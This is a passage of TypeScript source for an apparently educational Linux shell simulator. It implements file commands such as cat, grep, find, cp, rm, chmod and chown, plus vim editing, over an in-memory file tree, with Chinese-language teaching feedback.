    state.exitCode = 0;
    syncPwd(state, from);
    return result(state, [], `切换到了 ${pathToDisplay(state.cwd, home)}`, "path", "cd");
  }

  // ── cat ──
  if (cmd === "cat") {
    const numbered = hasFlag("-n");
    const filePath = args.find(a => !a.startsWith("-")) || "";
    if (!filePath) return result(state, [err("cat: missing file operand")], "缺少文件参数", "terminal", "error");
    const resolvedPath = resolvePath(state.cwd, filePath, home);
    // Check /proc virtual files
    const procContent = getProcContent(resolvedPath);
    if (procContent !== null) {
      const lines = procContent.split("\n");
      if (numbered) return result(state, lines.map((l, i) => ({ text: `${String(i + 1).padStart(6)}  ${l}` })), `带行号阅读了 ${filePath}`, "file", "cat-n");
      return result(state, lines.map(l => ({ text: l })), `读取了 ${filePath}`, "file", "cat");
    }
    const res = probe(root, resolvedPath, effectiveUser, "file", home);
    if (res.error === "missing") return result(state, [linuxError("cat", filePath, "missing")], "文件不存在", "file", "error");
    if (res.error === "notfile") return result(state, [linuxError("cat", filePath, "notfile")], "是目录不是文件", "file", "error");
    if (res.error === "denied") return result(state, [linuxError("cat", filePath, "denied")], "权限不足", "permissions", "error");
    const node = res.node!;
    const content = node.content || "";
    const lines = content.split("\n");
    if (numbered) return result(state, lines.map((l, i) => ({ text: `${String(i + 1).padStart(6)}  ${l}` })), `带行号阅读了 ${filePath}`, "file", "cat-n");
    return result(state, lines.map(l => ({ text: l })), `读取了 ${filePath} 的内容`, "file", "cat");
  }

  // ── head ──
  if (cmd === "head") {
    // -c 按字节取（head -c 20 就是头 20 个字节），和 -n 按行取是两回事
    const byteMatch = /-c\s*(\d+)/.exec(args.join(" "));
    const n = parseInt(args[args.indexOf("-n") + 1] || args.find(a => /^-\d+$/.test(a))?.slice(1) || "10");
    const filePath = args.find(a => !a.startsWith("-") && !/^\d+$/.test(a)) || "";
    if (!filePath) return result(state, [err("head: missing file operand")], "缺少文件参数", "terminal", "error");
    const resolvedPath = resolvePath(state.cwd, filePath, home);
    const res = probe(root, resolvedPath, effectiveUser, "file", home);
    if (res.error === "missing") return result(state, [linuxError("head", filePath, "missing")], "文件不存在", "file", "error");
    if (res.error === "notfile") return result(state, [linuxError("head", filePath, "notfile")], "是目录不是文件", "file", "error");
    if (res.error === "denied") return result(state, [linuxError("head", filePath, "denied")], "权限不足", "permissions", "error");
    const content = res.node!.content || "";
    if (byteMatch) {
      const bytes = Number(byteMatch[1]);
      return result(state, [{ text: byteSlice(content, 0, bytes) }], `只读取了文件开头 ${bytes} 个字节`, "file", "head");
    }
    const lines = fileLines(content).slice(0, n);
    return result(state, lines.map(l => ({ text: l })), `只读取了文件开头 ${n} 行`, "file", "head");
  }

  // ── tail ──
  if (cmd === "tail") {
    const byteMatch = /-c\s*(\d+)/.exec(args.join(" "));
    const n = parseInt(args[args.indexOf("-n") + 1] || args.find(a => /^-\d+$/.test(a))?.slice(1) || "10");
    const filePath = args.find(a => !a.startsWith("-") && !/^\d+$/.test(a)) || "";
    if (!filePath) return result(state, [err("tail: missing file operand")], "缺少文件参数", "terminal", "error");
    const resolvedPath = resolvePath(state.cwd, filePath, home);
    const res = probe(root, resolvedPath, effectiveUser, "file", home);
    if (res.error === "missing") return result(state, [linuxError("tail", filePath, "missing")], "文件不存在", "file", "error");
    if (res.error === "notfile") return result(state, [linuxError("tail", filePath, "notfile")], "是目录不是文件", "file", "error");
    if (res.error === "denied") return result(state, [linuxError("tail", filePath, "denied")], "权限不足", "permissions", "error");
    const content = res.node!.content || "";
    if (byteMatch) {
      const bytes = Number(byteMatch[1]);
      return result(state, [{ text: byteSlice(content, bytes, null) }], `只读取了文件结尾 ${bytes} 个字节`, "file", "tail");
    }
    if (hasFlag("-f")) {
      const tailLines = fileLines(content).slice(-n);
      return result(state, [
        ...tailLines.map(l => ({ text: l })),
        { text: "INFO  [10:24:01] nginx: worker process ready", tone: "success" },
        { text: "INFO  [10:24:02] nginx: listening on port 80" },
        warn("^C (tail -f is a simulation: run any other command to continue)"),
      ], `实时跟踪了 ${filePath} 的新日志`, "file", "tail-f");
    }
    const lines = fileLines(content).slice(-n);
    return result(state, lines.map(l => ({ text: l })), `只读取了文件结尾 ${n} 行`, "file", "tail");
  }

  // ── grep ──
  if (cmd === "grep") {
    const keyword = args.find(a => !a.startsWith("-")) || "";
    const ignoreCase = hasFlag("-i");
    const recursive = hasFlag("-r") || hasFlag("-R");
    const showLineNum = hasFlag("-n");
    const invert = hasFlag("-v");
    // -c / -l / -w 用严格的短选项解析：这三个字母要是被别的参数误命中，输出会整个反过来
    const grepLetters = new Set(args.filter(a => /^-[a-zA-Z]+$/.test(a)).flatMap(a => a.slice(1).split("")));
    const countOnly = grepLetters.has("c");
    const listOnly = grepLetters.has("l");
    const wholeWord = grepLetters.has("w");
    const filePaths = args.filter(a => !a.startsWith("-") && a !== keyword);
    if (!keyword) return result(state, [err("grep: missing pattern")], "缺少搜索模式", "terminal", "error");
    if (filePaths.length === 0 && !recursive) return result(state, [err("grep: missing file operand")], "缺少文件参数", "terminal", "error");
    // 真机 grep 的 PATTERN 是正则（[error] 是字符组），-w 加上词界，-i 忽略大小写
    const re = new RegExp(wholeWord ? `\\b(?:${keyword})\\b` : keyword, ignoreCase ? "i" : "");
    /** 命中哪些行，顺带记着行号 —— -n 要打的是它在文件里的真实行号 */
    const hitsIn = (content: string) =>
      fileLines(content)
        .map((line, index) => ({ line, number: index + 1 }))
        .filter(({ line }) => re.test(line) !== invert);

    if (recursive) {
      const searchPath = filePaths[0] ? resolvePath(state.cwd, filePaths[0], home) : state.cwd;
      const dirProbe = probe(root, searchPath, effectiveUser, "enter", home);
      if (dirProbe.error === "missing") return result(state, [linuxError("grep", filePaths[0] || searchPath, "missing")], "路径不存在", "file", "error");
      if (dirProbe.error === "denied") return result(state, [linuxError("grep", filePaths[0] || searchPath, "denied")], "权限不足", "file", "error");
      const denied: string[] = [];
      const results = grepRecursive(root, searchPath, keyword, ignoreCase, showLineNum, effectiveUser, denied);
      // 递归时真机每行都带文件名前缀；-c 数每个文件几行，-l 只报文件名
      const byFile = new Map<string, number>();
      for (const line of results) {
        const file = line.slice(0, line.indexOf(":"));
        byFile.set(file, (byFile.get(file) || 0) + 1);
      }
      if (listOnly) {
        return result(state, Array.from(byFile.keys()).map(text => ({ text })), `列出含有 "${keyword}" 的文件（${byFile.size} 个）`, "file", "grep-list");
      }
      if (countOnly) {
        return result(state, Array.from(byFile, ([file, count]) => ({ text: `${file}:${count}` })), `统计了 ${byFile.size} 个文件里 "${keyword}" 的命中行数`, "file", "grep-count");
      }
      const out: ShellLine[] = results.map(l => ({
        text: l,
        tone: l.toLowerCase().includes("error") ? "alert" : l.toLowerCase().includes("warn") ? "warn" : "normal",
      }));
      for (const d of denied) out.push({ text: `grep: ${d}: Permission denied`, tone: "warn" });
      return result(state, out, `递归搜索 "${keyword}"，命中 ${results.length} 行${denied.length ? `（${denied.length} 处无权限已跳过）` : ""}`, "file", "grep");
    }

    // 多个文件时真机给每行加 "文件名:" 前缀，还允许「有的文件不存在」——报错继续，不是整体失败
    const multi = filePaths.length > 1;
    const out: ShellLine[] = [];
    let hits = 0;
    for (const filePath of filePaths) {
      const resolvedPath = resolvePath(state.cwd, filePath, home);
      const res = probe(root, resolvedPath, effectiveUser, "file", home);
      if (res.error) {
        const reason = res.error === "missing" ? "No such file or directory" : res.error === "notfile" ? "Is a directory" : "Permission denied";
        if (!multi) {
          if (res.error === "denied") return result(state, [linuxError("grep", filePath, "denied")], "权限不足", "permissions", "error");
          return result(state, [linuxError("grep", filePath, res.error)], res.error === "missing" ? "文件不存在" : "是目录不是文件", "file", "error");
        }
        out.push({ text: `grep: ${filePath}: ${reason}`, tone: "error" });
        continue;
      }
      const found = hitsIn(res.node!.content || "");
      hits += found.length;
      if (listOnly) {
        if (found.length) out.push({ text: filePath });
        continue;
      }
      if (countOnly) {
        out.push({ text: multi ? `${filePath}:${found.length}` : `${found.length}` });
        continue;
      }
      const tone = (l: string) => (l.toLowerCase().includes("error") ? "alert" : l.toLowerCase().includes("warn") ? "warn" : "normal") as ShellLine["tone"];
      out.push(...found.map(f => ({ text: `${multi ? filePath + ":" : ""}${showLineNum ? `${f.number}:` : ""}${f.line}`, tone: tone(f.line) })));
    }
    const target = multi ? `${filePaths.length} 个文件` : filePaths[0];
    if (countOnly) return result(state, out, `统计了 ${target} 里 "${keyword}" 的命中行数：${hits}`, "file", "grep-count");
    if (listOnly) return result(state, out, `列出含有 "${keyword}" 的文件`, "file", "grep-list");
    if (invert) {
      if (hits === 0) return result(state, [], `反选 "不含 ${keyword} 的行"：所有行都含这个关键词`, "file", "grep-v");
      return result(state, out, `反选 "不含 ${keyword} 的行"，共 ${hits} 行`, "file", "grep-v");
    }
    if (hits === 0) return result(state, [], `grep "${keyword}" 在 ${target} 里没有匹配`, "file", "grep");
    return result(state, out, `在 ${target} 中搜索 "${keyword}"，命中 ${hits} 行${ignoreCase ? "（忽略大小写）" : ""}${wholeWord ? "（整词匹配）" : ""}`, "file", "grep");
  }

  // ── find ──
  if (cmd === "find") {
    const searchPath = args[0] && !args[0].startsWith("-") ? args[0] : ".";
    const resolvedPath = resolvePath(state.cwd, searchPath, home);
    const startProbe = probe(root, resolvedPath, effectiveUser, "enter", home);
    if (startProbe.error === "missing") return result(state, [err(`find: '${searchPath}': No such file or directory`)], "起始路径不存在", "filesystem", "error");
    if (startProbe.error === "denied") return result(state, [err(`find: '${searchPath}': Permission denied`)], "没有权限进入该目录", "permissions", "error");
    if (startProbe.error === "notdir") return result(state, [err(`find: '${searchPath}': Not a directory`)], "不是目录", "filesystem", "error");
    const nameIdx = args.indexOf("-name");
    const typeIdx = args.indexOf("-type");
    const userIdx = args.indexOf("-user");
    const sizeIdx = args.indexOf("-size");
    const opts: { name?: string; type?: "file" | "dir" | "symlink"; user?: string; size?: string; asUser?: LinuxUser; denied?: string[] } = {
      asUser: effectiveUser,
      denied: [],
    };
    if (nameIdx >= 0) opts.name = args[nameIdx + 1]?.replace(/["']/g, "");
    if (typeIdx >= 0) {
      const t = args[typeIdx + 1];
      // 真机写法：-type f / -type d / -type l
      opts.type = t === "d" ? "dir" : t === "l" ? "symlink" : "file";
    }
    if (userIdx >= 0) opts.user = args[userIdx + 1];
    if (sizeIdx >= 0) opts.size = args[sizeIdx + 1];
    const results = findFiles(root, resolvedPath, opts);
    const out: ShellLine[] = results.map(l => ({ text: l }));
    for (const d of opts.denied || []) out.push({ text: `find: '${d}': Permission denied`, tone: "warn" });
    if (results.length === 0) out.unshift({ text: "(没有找到匹配的文件)" });
    return result(state, out, `在 ${searchPath} 中找到了 ${results.length} 个匹配项${opts.denied?.length ? `（跳过 ${opts.denied.length} 个无权限目录）` : ""}`, "filesystem", "find");
  }

  // ── cp ──
  if (cmd === "cp") {
    const srcArg = args.find(a => !a.startsWith("-")) || "";
    const dstArg = args.filter(a => !a.startsWith("-"))[1] || "";
    if (!srcArg || !dstArg) return result(state, [err("cp: missing operand")], "缺少参数", "terminal", "error");
    const srcPath = resolvePath(state.cwd, srcArg, home);
    const dstPath = resolvePath(state.cwd, dstArg, home);
    const srcProbe = probe(root, srcPath, effectiveUser, "read", home);
    if (srcProbe.error === "missing") return result(state, [linuxError("cp", srcArg, "missing")], "源文件不存在", "filesystem", "error");
    if (srcProbe.error === "denied") return result(state, [linuxError("cp", srcArg, "denied")], "源文件没有读权限", "permissions", "error");
    const srcNode = srcProbe.node!;
    if (srcNode.type === "dir" && !(hasFlag("-r") || hasFlag("-R") || hasFlag("-a"))) {
      return result(state, [err(`cp: -r not specified; omitting directory '${srcArg}'`)], "复制目录需要 -r 参数", "filesystem", "error");
    }
    let finalDstPath = dstPath;
    const dstNode = getNode(root, dstPath, home);
    if (dstNode && dstNode.type === "dir") finalDstPath = dstPath + "/" + srcNode.name;
    const dstProbe = probeParentWritable(root, finalDstPath, effectiveUser);
    if (dstProbe.error === "missing") return result(state, [linuxError("cp", dstArg, "missing")], "目标目录不存在", "filesystem", "error");
    if (dstProbe.error === "denied") return result(state, [err(`cp: cannot create '${dstArg}': Permission denied`)], "目标目录不可写", "permissions", "error");
    const copied = copyNode(srcNode, basename(finalDstPath));
    // 真机上普通 cp 创建出来的文件归「执行复制的人」，不是源文件的属主；
    // 只有 cp -p / cp -a 才连属主和权限一起保留。
    if (!(hasFlag("-p") || hasFlag("-a"))) {
      const newOwner = effectiveUser.name;
      const newGroup = effectiveUser.groups[0] || effectiveUser.name;
      const retagCopy = (n: FsNode) => {
        n.owner = newOwner;
        n.group = newGroup;
        if (n.children) for (const c of n.children.values()) retagCopy(c);
      };
      retagCopy(copied);
    }
    setNode(root, finalDstPath, copied);
    // cp -v：真机每复制一个文件就报一句 '源' -> '目标'，不安静的那种 cp
    const dstLabel = dstNode && dstNode.type === "dir" ? `${dstArg.replace(/\/+$/, "")}/${srcNode.name}` : dstArg;
    return result(state, hasFlag("-v") ? [{ text: `'${srcArg}' -> '${dstLabel}'` }] : [], `复制了 ${srcArg} → ${dstArg}（原件完好）`, "filesystem", "cp");
  }

  // ── mv ──
  if (cmd === "mv") {
    const srcArg = args.find(a => !a.startsWith("-")) || "";
    const dstArg = args.filter(a => !a.startsWith("-"))[1] || "";
    if (!srcArg || !dstArg) return result(state, [err("mv: missing operand")], "缺少参数", "terminal", "error");
    const srcPath = resolvePath(state.cwd, srcArg, home);
    const dstPath = resolvePath(state.cwd, dstArg, home);
    const srcNode = getNode(root, srcPath, home);
    if (!srcNode) return result(state, [linuxError("mv", srcArg, "missing")], "源文件不存在", "filesystem", "error");
    // 源目录必须有写权限（要从里面把文件摘掉）
    const srcParentProbe = probeParentWritable(root, srcPath, effectiveUser);
    if (srcParentProbe.error === "denied") return result(state, [err(`mv: cannot move '${srcArg}' to '${dstArg}': Permission denied`)], "源目录不可写", "permissions", "error");
    const srcParent = getParentNode(root, srcPath);
    if (srcParent && !canRemoveFrom(srcParent.parent, srcNode, effectiveUser)) {
      return result(state, [err(`mv: cannot move '${srcArg}': Operation not permitted (sticky bit)`)], "受 sticky bit 保护", "permissions", "error");
    }
    let finalDstPath = dstPath;
    const dstNode = getNode(root, dstPath, home);
    if (dstNode && dstNode.type === "dir") finalDstPath = dstPath + "/" + srcNode.name;
    const dstProbe = probeParentWritable(root, finalDstPath, effectiveUser);
    if (dstProbe.error === "missing") return result(state, [linuxError("mv", dstArg, "missing")], "目标目录不存在", "filesystem", "error");
    if (dstProbe.error === "denied") return result(state, [err(`mv: cannot move '${srcArg}' to '${dstArg}': Permission denied`)], "目标目录不可写", "permissions", "error");
    const isRename = dirname(srcPath) === dirname(finalDstPath) && basename(srcPath) !== basename(finalDstPath);
    deleteNode(root, srcPath);
    const moved = copyNode(srcNode, basename(finalDstPath));
    setNode(root, finalDstPath, moved);
    // mv -v：真机报的是 renamed '源' -> '目标'（目录目标会拼出完整路径）
    const movedLabel = dstNode && dstNode.type === "dir" ? `${dstArg.replace(/\/+$/, "")}/${srcNode.name}` : dstArg;
    const mvLines = hasFlag("-v") ? [{ text: `renamed '${srcArg}' -> '${movedLabel}'` }] : [];
    return result(state, mvLines, isRename ? `重命名了 ${srcArg} → ${dstArg}` : `把 ${srcArg} 移动到了 ${dstArg}`, "filesystem", isRename ? "mv-rename" : "mv");
  }

  // ── mkdir ──
  if (cmd === "mkdir") {
    const recursive = hasFlag("-p");
    const dirName = args.find(a => !a.startsWith("-")) || "newdir";
    const resolvedPath = resolvePath(state.cwd, dirName, home);
    const parentPath = dirname(resolvedPath);
    const parentNode = getNode(root, parentPath);
    if (recursive) {
      // -p：中间层目录不存在也照样建出来，但要先找到「最靠下那个已存在的祖先」检查写权限
      let walk = parentPath;
      let anchor = getNode(root, walk);
      while (!anchor && walk !== "/" && walk !== ".") {
        const up = dirname(walk);
        if (up === walk) break;
        walk = up;
        anchor = getNode(root, walk);
      }
      if (!anchor) return result(state, [err(`mkdir: cannot create directory '${dirName}': No such file or directory`)], "找不到可写的父目录", "filesystem", "error");
      if (anchor.type !== "dir") return result(state, [err(`mkdir: cannot create directory '${dirName}': Not a directory`)], "父路径不是目录", "filesystem", "error");
      if (!canWrite(anchor, effectiveUser)) return result(state, [err(`mkdir: cannot create directory '${dirName}': Permission denied`)], "权限不足", "permissions", "error");
      const alreadyThere = getNode(root, resolvedPath);
      if (alreadyThere) {
        if (alreadyThere.type !== "dir") return result(state, [err(`mkdir: cannot create directory '${dirName}': File exists`)], "同名文件已存在", "filesystem", "error");
        return result(state, [], `目录 ${dirName} 已经存在（-p 不报错，也不改动）`, "filesystem", "mkdir");
      }
      makeDirs(root, resolvedPath, effectiveUser.name, effectiveUser.groups[0] || effectiveUser.name, 0o755);
    } else {
      if (!parentNode || parentNode.type !== "dir") return result(state, [err(`mkdir: cannot create directory '${dirName}': No such file or directory`)], "父目录不存在（多层目录要加 -p）", "filesystem", "error");
      if (!canWrite(parentNode, effectiveUser)) return result(state, [err(`mkdir: cannot create directory '${dirName}': Permission denied`)], "权限不足", "permissions", "error");
      const existing = getNode(root, resolvedPath);
      if (existing) return result(state, [err(`mkdir: cannot create directory '${dirName}': File exists`)], "目录已存在", "filesystem", "error");
      makeDir(root, resolvedPath, effectiveUser.name, effectiveUser.groups[0] || effectiveUser.name, 0o755);
    }
    return result(state, [], `创建了${recursive ? "多级" : ""}目录 ${dirName}`, "filesystem", "mkdir");
  }

  // ── touch ──
  if (cmd === "touch") {
    // 参数里的第一个「不是选项」的词才是文件名 —— touch -a f 要动的是 f，不是 -a
    const fileName = args.find(a => !a.startsWith("-")) || "newfile";
    const resolvedPath = resolvePath(state.cwd, fileName, home);
    const existing = getNode(root, resolvedPath, home);
    if (existing) {
      // 真机 touch 一个没写权限的文件会报错，而不是默默成功
      if (!canWrite(existing, effectiveUser)) {
        return result(state, [err(`touch: cannot touch '${fileName}': Permission denied`)], "没有写权限", "permissions", "error");
      }
      existing.modified = new Date();
      return result(state, [], `更新了 ${fileName} 的时间戳`, "file", "touch");
    }
    // touch -c：文件不存在时连创建都不做，也不报错（真机就是这么安静）
    if (hasFlag("-c")) return result(state, [], `touch -c：${fileName} 不存在，什么都不做`, "file", "touch");
    const parentProbe = probeParentWritable(root, resolvedPath, effectiveUser);
    if (parentProbe.error === "missing") return result(state, [err(`touch: cannot touch '${fileName}': No such file or directory`)], "父目录不存在", "filesystem", "error");
    if (parentProbe.error === "denied") return result(state, [err(`touch: cannot touch '${fileName}': Permission denied`)], "权限不足", "permissions", "error");
    makeFile(root, resolvedPath, "", effectiveUser.name, effectiveUser.groups[0] || effectiveUser.name, 0o644);
    return result(state, [], `创建了空文件 ${fileName}`, "file", "touch");
  }

  // ── rm ──
  if (cmd === "rm") {
    const recursive = hasFlag("-r") || hasFlag("-rf") || hasFlag("-R");
    // rm -f：文件不存在时不报错也不输出（真机就靠这个「安静」在脚本里反复删同一个名字）—— -f 的 f 就是 force
    const force = hasFlag("-f") || hasFlag("--force");
    const targetName = args.find(a => !a.startsWith("-")) || "";
    if (!targetName) return result(state, [err("rm: missing operand")], "缺少参数", "terminal", "error");
    const resolvedPath = resolvePath(state.cwd, targetName, home);
    const node = getNode(root, resolvedPath, home);
    if (!node) {
      if (force) return result(state, [], `${targetName} 本来就不存在，rm -f 一声不响`, "filesystem", "rm");
      return result(state, [linuxError("rm", targetName, "missing")], "文件不存在", "filesystem", "error");
    }
    if (node.type === "dir" && !recursive) return result(state, [err(`rm: cannot remove '${targetName}': Is a directory (use -r)`)], "是目录，需要 -r 参数", "filesystem", "error");
    const parentNode = getParentNode(root, resolvedPath);
    if (!parentNode) return result(state, [linuxError("rm", targetName, "missing")], "路径不存在", "filesystem", "error");
    if (!canWrite(parentNode.parent, effectiveUser)) return result(state, [err(`rm: cannot remove '${targetName}': Permission denied`)], "目录不可写", "permissions", "error");
    if (!canRemoveFrom(parentNode.parent, node, effectiveUser)) {
      return result(state, [err(`rm: cannot remove '${targetName}': Operation not permitted (sticky bit)`)], "受 sticky bit 保护：/tmp 里只能删自己的文件", "permissions", "error");
    }
    // rm -v：真机把删掉的每个名字都报一句；目录是后序（先里面的，最后自己）
    const verboseLines: { text: string }[] = [];
    if (hasFlag("-v")) {
      const walkRm = (n: FsNode, label: string) => {
        if (n.type === "dir" && n.children) {
          for (const [childName, child] of n.children) walkRm(child, `${label.replace(/\/+$/, "")}/${childName}`);
        }
        verboseLines.push({ text: `removed '${label}'` });
      };
      walkRm(node, targetName);
    }
    deleteNode(root, resolvedPath);
    return result(state, verboseLines, `删除了 ${targetName}${targetName.includes("big.log") ? "，磁盘压力下降" : ""}`, "disk", targetName.includes("big.log") ? "clean" : "rm");
  }

  // ── echo ──
  if (cmd === "echo") {
    // 引号里的内容整体输出，变量照样展开：echo "HOME 是 $HOME"
    const text = expandVars(args.join(" "), vars, home).replace(/^['"]|['"]$/g, "");
    return result(state, [{ text }], "让终端输出了一段文本", "terminal", "echo");
  }

  // ── ln ──
  if (cmd === "ln") {
    if (hasFlag("-s")) {
      const target = args.find(a => !a.startsWith("-")) || "";
      const linkName = args.filter(a => !a.startsWith("-"))[1] || "";
      if (!target || !linkName) return result(state, [err("ln: missing operand")], "缺少参数", "terminal", "error");
      const resolvedLink = resolvePath(state.cwd, linkName, home);
      const parentNode = getParentNode(root, resolvedLink);
      if (!parentNode || !canWrite(parentNode.parent, effectiveUser)) return result(state, [err(`ln: ${linkName}: Permission denied`)], "权限不足", "permissions", "error");
      makeSymlink(root, resolvedLink, target, effectiveUser.name, effectiveUser.groups[0] || effectiveUser.name);
      return result(state, [], `创建了软链接 ${linkName} → ${target}`, "filesystem", "ln-s");
    }
    return result(state, [err("ln: missing file operand")], "命令未识别", "terminal", "error");
  }

  // ── chmod ──
  if (cmd === "chmod") {
    const modeArg = args[0] || "";
    const filePath = args[1] || "";
    if (!modeArg || !filePath) return result(state, [err("chmod: missing operand")], "缺少参数", "terminal", "error");
    const resolvedPath = resolvePath(state.cwd, filePath, home);
    const node = getNode(root, resolvedPath, home);
    if (!node) return result(state, [linuxError("chmod", filePath, "missing")], "文件不存在", "filesystem", "error");
    if (effectiveUser.uid !== 0 && node.owner !== effectiveUser.name) {
      return result(state, [err(`chmod: ${filePath}: Operation not permitted`)], "只有文件所有者或 root 能修改权限", "permissions", "error");
    }
    node.mode = parseMode(modeArg, node.mode);
    node.modified = new Date();
    const modeStr = modeToString(node.mode);
    const octal = "0" + (node.mode & 0o7777).toString(8).padStart(3, "0");
    return result(state, [], `修改了 ${filePath} 的权限为 ${modeStr} (${octal})`, "permissions", "chmod");
  }

  // ── chown ──
  if (cmd === "chown") {
    const ownerArg = args[0] || "";
    const filePath = args[1] || "";
    if (!ownerArg || !filePath) return result(state, [err("chown: missing operand")], "缺少参数", "terminal", "error");
    const resolvedPath = resolvePath(state.cwd, filePath, home);
    const res = probe(root, resolvedPath, effectiveUser, null, home);
    if (res.error === "missing") return result(state, [linuxError("chown", filePath, "missing")], "文件不存在", "filesystem", "error");
    // 真机顺序：先查文件、再查权限，这样学生能分清「文件不存在」和「没权限」
    if (!isRoot) {
      return result(state, [err(`chown: changing ownership of '${filePath}': Operation not permitted`)], "只有 root 能修改所有者", "permissions", "error");
    }
    const [ownerPart, groupPart, ...restParts] = ownerArg.split(":");
    if (restParts.length > 0) return result(state, [err(`chown: invalid spec: '${ownerArg}'`)], "参数格式错误", "terminal", "error");
    if (ownerPart && !state.users?.[ownerPart]) {
      return result(state, [err(`chown: invalid user: '${ownerPart}'`)], `用户 ${ownerPart} 不存在`, "permissions", "error");
    }
    if (groupPart && !state.groups?.[groupPart]) {
      return result(state, [err(`chown: invalid group: '${groupPart}'`)], `用户组 ${groupPart} 不存在`, "permissions", "error");
    }
    const node = res.node!;
    if (ownerPart) node.owner = ownerPart;
    if (groupPart) node.group = groupPart;
    node.modified = new Date();
    const detail = ownerPart && groupPart ? `${ownerPart}:${groupPart}`
      : ownerPart ? `所有者 ${ownerPart}（组不变）`
        : `所属组 ${groupPart}（所有者不变）`;
    return result(state, [], `修改了 ${filePath} 的${detail}`, "permissions", "chown");
  }

  // ── vim/vi ──
  if (cmd === "vim" || cmd === "vi") {
    const file = args[0] || "diary.txt";
    const resolvedPath = resolvePath(state.cwd, file, home);
    const existing = getNode(root, resolvedPath, home);
    if (existing && existing.type === "dir") return result(state, [err(`vim: ${file}: Is a directory`)], "是目录，无法编辑", "file", "error");
    if (existing && !canWrite(existing, effectiveUser)) {
      return result(state, [err(`vim: ${file}: Permission denied`)], "没有写权限，打开也只能只读", "permissions", "error");
    }
    if (!existing) {
      const parentProbe = probeParentWritable(root, resolvedPath, effectiveUser);
      if (parentProbe.error === "denied") return result(state, [err(`vim: ${file}: Permission denied`)], "目录不可写", "permissions", "error");
      if (parentProbe.error === "missing") return result(state, [err(`vim: ${file}: No such file or directory`)], "目录不存在", "filesystem", "error");
    }
    state.vimTarget = resolvedPath;
    // 记住「这个 vim 是谁开的」：sudo vim 改完 :wq 时要按 sudo 的身份去写盘
    state.vimUser = sudoTarget || (state.currentUser || "student");
    // 普通文件会话：:wq 走文件写盘那条路（不带校验、不打印 installing new crontab）
    state.vimKind = "file";
    state.crontabUser = undefined;
    // 打开时把已有内容装进缓冲区：插入模式敲的字追加在后面，:wq 一起写回
    state.vimBuffer = existing?.content ?? "";
    // 真机 vim 打开文件：先铺内容，下面补 ~ 空行，最后是状态行
    const body = existing?.content ? existing.content.split("\n") : [];
    const name = basename(resolvedPath);
    const FILLER = 6;
    return result(state, [
      ...body.map(l => ({ text: l })),
      ...Array.from({ length: Math.max(FILLER - body.length, 1) }, () => ({ text: "~" })),
      { text: existing ? `"${name}" ${body.length}L, ${(existing.content || "").length}C` : `"${name}" [New File]`, tone: "info" },
      warn("(type i to insert text, Esc to stop, :wq to save and quit, :q! to discard)"),
    ], `打开了 vim 编辑器 ${file}`, "file", "vim");
  }
  // vim 的替换命令 :s/old/new/[g]（加 % 表示整个文件）—— 改配置文件里的一行字全靠它：
  // 插入模式只能往后追加，改不了已经写在文件里的内容
  const subCmd = /^:(%?)(?:s|substitute)([^A-Za-z0-9])(.*)$/.exec(command.trim());
  if (subCmd) {
    if (!state.vimTarget) {
      return result(state, [err(`bash: ${cmd}: command not found`)], "vim 没开，这不是 shell 命令", "file", "error");
    }
    // 分隔符是第一个字符（/ 或 | 或 # 都行），按它切三段：旧串 / 新串 / flags
    const delim = subCmd[2];
    const parts: string[] = [];
    let piece = "";
    for (let i = 0; i < subCmd[3].length; i += 1) {
      const ch = subCmd[3][i];
      if (ch === "\\" && i + 1 < subCmd[3].length) { piece += ch + subCmd[3][i + 1]; i += 1; continue; }
      if (ch === delim && parts.length < 2) { parts.push(piece); piece = ""; continue; }
      piece += ch;
    }
    parts.push(piece);
    const rangeAll = subCmd[1] === "%";
    const global = (parts[2] || "").includes("g");
    // 转义解回来：\/ 是分隔符本身，\n 是真的换行（真机 vim 的 :s 就这么干）
    const unesc = (text: string) => text.replace(/\\(.)/g, (_, c: string) => (c === "n" ? "\n" : c));
    const oldText = unesc(parts[0] || "");
    const newText = unesc(parts[1] || "");
    if (!oldText) return result(state, [err("E486: Pattern not found")], "查找内容是空的", "file", "error");
    const bufLines = (state.vimBuffer ?? "").split("\n");
    let hits = 0;
    const nextLines = bufLines.map((line, idx) => {
      // 没写 % 就只动光标所在那一行；vim 打开文件时光标停在第 1 行
      if (!rangeAll && idx !== 0) return line;
      if (!line.includes(oldText)) return line;
      if (global) {
        hits += line.split(oldText).length - 1;
        return line.split(oldText).join(newText);
      }
      hits += 1;
      return line.replace(oldText, newText);
    });
    if (!hits) {
      // 真机 vim 的 :s 只作用于当前行：整份文件替换必须写成 :%s，这里照实教回去
      const elsewhere = !rangeAll && bufLines.slice(1).some((l) => l.includes(oldText));
      return result(state, [err(`E486: Pattern not found: ${oldText}`)], elsewhere
        ? "第 1 行里没有这段字：:s 只替换光标所在那一行，整份文件要写 :%s"
        : "没找到要替换的内容（改完记得 :wq 才落盘）", "file", "error");
    }
    state.vimBuffer = nextLines.join("\n");
    const subName = basename(state.vimTarget);
    return result(state, [
      { text: `${hits} substitution${hits > 1 ? "s" : ""} on ${rangeAll && bufLines.length > 1 ? `${bufLines.length} lines` : "1 line"}`, tone: "success" },
      warn("(type :wq to save and quit, :q! to discard)"),
    ], `在 vim 里把 ${oldText} 替换成 ${newText}（${hits} 处，${subName} 还没写盘）`, "file", "vim-write");
  }

  // vim 的退出/保存命令：只在 vim 打开着的时候才有意义，否则就是普通 shell 里敲了个不存在的命令
  if ([":wq", ":x", ":q!", ":q", ":w"].includes(cmd) || [":wq", ":x", ":q!", ":q", ":w"].includes(command)) {
    if (!state.vimTarget) {
      return result(state, [err(`bash: ${cmd}: command not found`)], "vim 没开，这不是 shell 命令", "file", "error");
    }
    const filePath = state.vimTarget;
    const name = basename(filePath);
    const discard = cmd === ":q!" || cmd === ":q";
    const write = cmd === ":wq" || cmd === ":x" || cmd === ":w";
    if (cmd === ":q" && (getNode(root, filePath, home)?.content ?? "") !== (state.vimBuffer ?? "")) {
      // 真机 vim：改过没保存就 :q 会被拒绝，要 :q! 才丢得掉
      return result(state, [err(`E37: No write since last change (add ! to override)`)], "有改动没保存，:q 退不出去（教学提示：:wq 保存退出 / :q! 放弃改动）", "file", "error");
    }
    if (write) {
      // ── crontab -e 打开的这份缓冲区：先校验时间字段，再按「计划表主人」的身份写盘 ──
      // 真 crontab 是 setgid 程序：普通用户照样能改自己的计划表，所以这里不查父目录写权限
      // （/var/spool/cron/crontabs 是 1730 root:crontab，按普通文件权限永远写不进去）。
      if (state.vimKind === "crontab" && state.crontabUser) {
        const targetName = state.crontabUser;
        const bad = crontabErrors(state.vimBuffer ?? "");
        if (bad.length) {
